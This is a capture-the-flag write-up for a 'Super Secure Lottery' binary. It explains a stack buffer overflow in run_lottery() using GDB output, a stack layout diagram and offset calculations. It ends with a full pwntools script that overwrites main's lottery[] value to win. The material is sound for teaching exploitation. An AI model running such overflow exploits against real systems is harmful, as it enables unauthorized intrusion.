# Challenge `Super Secure Lottery` writeup

- **Vulnerability**:
  Buffer Overflow (Stack-based) with Data-Pointer Modification
  
- **Where**:
  `run_lottery()` function specifically in these 2 lines:
  ```c
  char guess[LOTTERY_LEN] = {0}; 
  read(0, guess, GUESS_SIZE);     
  ```
  They allocated different sizes, 8 and 64 respectevely which later on would cause problems in:

- **Impact**: 
  - Allows attacker to win the lottery without guessing the random 8-byte value
  - By overflowing the `guess` buffer across stack frames, we can overwrite the actual `lottery[]` array in `main`'s stack frame with a known value

- **NOTE**: 
  - Binary compiled with stack canaries enabled (protection against return address overwrites)
  - Binary compiled with `-no-pie` (fixed code addresses)
  - NX enabled (non-executable stack)

## Steps to reproduce

- 1. **Analyze the vulnerable code**

  Examine `lottery.c`:
  ```c
  void run_lottery(const char* prize) {
      char guess[LOTTERY_LEN] = {0};  // 8 bytes

      while (1) {
          printf("What is your guess: ");
          read(0, guess, GUESS_SIZE);  // reads 64 bytes into 8-byte buffer!

          if (!memcmp(prize, guess, LOTTERY_LEN)) {
              printf("Congratulations! You won the lottery: %s\n", getflag());
          }
      }
  }
  ```

  The vulnerability is clear: `GUESS_SIZE` (64) >> `LOTTERY_LEN` (8), creating a 56-byte overflow.

- 2. **Debug with GDB to understand stack layout**

  Start GDB and disassemble the vulnerable function:
  ```bash
  gdb ./lottery
  pwndbg> disas run_lottery
  ```

  **Key observations from disassembly:**
  ```asm
  0x08048799 <+72>:    lea    eax,[ebp-0x14]      ; guess buffer at [ebp-0x14]
  0x0804879c <+75>:    push   eax
  0x08048797 <+70>:    push   0x40                ; GUESS_SIZE = 64 bytes
  0x0804879f <+78>:    call   0x8048490 <read@plt>
  ```

  The `guess` buffer is at `[ebp-0x14]`, meaning 20 bytes below the base pointer.

- 3. **Set breakpoint and examine stack during execution**

  ```bash
  pwndbg> break *run_lottery+72     # Break right before read()
  pwndbg> run
  pwndbg> info frame
  ```

  **Important output:**
  ```
  Stack level 0, frame at 0xffffc5a0:
  eip = 0x8048769 in run_lottery
  saved eip = 0x804885f
  Arglist at 0xffffc598, args: prize=0xffffc5b4
  Locals at 0xffffc598, Previous frame's sp is 0xffffc5a0
  Saved registers:
    ebx at 0xffffc594, ebp at 0xffffc598, eip at 0xffffc59c
  ```

  **Critical addresses identified:**
  - `run_lottery` frame ends at: `0xffffc5a0`
  - `prize` parameter (pointer): `0xffffc5b4` (in `main`'s frame)
  - Saved `ebp`: `0xffffc598`

- 4. **Calculate buffer and target addresses**

  ```bash
  pwndbg> print &guess
  $1 = (char (*)[8]) 0xffffc584

  pwndbg> print $ebp
  $2 = (void *) 0xffffc598

  pwndbg> info args
  prize = 0xffffc5b4 "\212\327^\255\327", <incomplete sequence \334>

  pwndbg> x/8bx prize
  0xffffc5b4:     0x8a    0xd7    0x5e    0xad    0xd7    0x37    0xdc    0x00
  ```

**Stack layout visualization:**
```
Address        Content               Offset from guess
─────────────────────────────────────────────────────
0xffffc584     guess[8]              +0   ← our buffer starts here
0xffffc58c     canary (4 bytes)      +8   ← stack canary protection
0xffffc590     padding               +12
0xffffc594     saved ebx             +16
0xffffc598     saved ebp             +20
0xffffc59c     return address        +24
0xffffc5a0     ← run_lottery frame ends, main frame begins
...
0xffffc5b4     lottery[8] in main    +48  ← TARGET: the actual lottery value
```

**Distance calculation:**
- From `guess` to `lottery[]`: `0xffffc5b4 - 0xffffc584 = 0x30 = 48 bytes`
- We can write 64 bytes total
- We have 16 bytes to spare after reaching the lottery value

### 5. **Understand the attack strategy**

The key insight: The `prize` pointer points to `main`'s `lottery[]` array at `0xffffc5b4`. By overflowing 48 bytes, we reach and **overwrite the actual lottery value** with a known value.

**The brilliant simplicity of the single-shot attack:**

Instead of requiring two iterations, we exploit a critical timing window:

1. We send a payload where:
   - Bytes [0-7]: Our known value (e.g., "AAAAAAAA") goes into `guess`
   - Bytes [48-55]: The **same** known value overwrites `main`'s `lottery[]`

2. When `memcmp(prize, guess, 8)` executes:
   - `prize` points to `0xffffc5b4` (the `lottery[]` we just overwrote)
   - `guess` contains our known value
   - Both locations now contain the same value!
   - **Immediate match** - no second round needed!

3. The flag prints before the function returns (where canary check happens)

**Why this works in a single shot:**
- The buffer overflow happens during `read()`
- The comparison happens immediately after in the same iteration
- By the time `memcmp()` executes, both `guess` and `lottery[]` contain our value
- No need for multiple rounds - it's all atomic!

### 6. **Craft the exploit payload**

```python
from pwn import *

io = remote('mustard.stt.rnl.tecnico.ulisboa.pt', 25161)

# Our known 8-byte value that we control
known_value = b'AAAAAAAA'

# Wait for prompt
io.recvuntil(b'What is your guess: ')

# Build payload with meaningful parts
guess_buffer = known_value           # [0-7]   Initial guess (will be overwritten below)
canary_overwrite = b'B' * 4          # [8-11]  Overwrite stack canary (crash later, don't care)
padding_to_lottery = b'C' * 36       # [12-47] Padding through saved ebp, return addr, into main's frame
lottery_overwrite = known_value      # [48-55] CRITICAL: Overwrite main's lottery[] with our known value
remaining_fill = b'D' * 8            # [56-63] Fill remaining overflow space (64 bytes total)

# Combine all parts into single payload
payload = guess_buffer + canary_overwrite + padding_to_lottery + lottery_overwrite + remaining_fill

# Send the payload - this does EVERYTHING in one shot:
# 1. Overwrites the lottery value in main's stack with our known value
# 2. memcmp() now compares our known value with itself
# 3. WIN! Flag is printed before crash
io.sendline(payload)

# Receive the flag (program crashes after, but we don't care)
response = io.recvall(timeout=3)
print(response.decode())
```

### 7. **Execute the exploit**
  get the flag



[POC](super_secure_lottery_poc.py)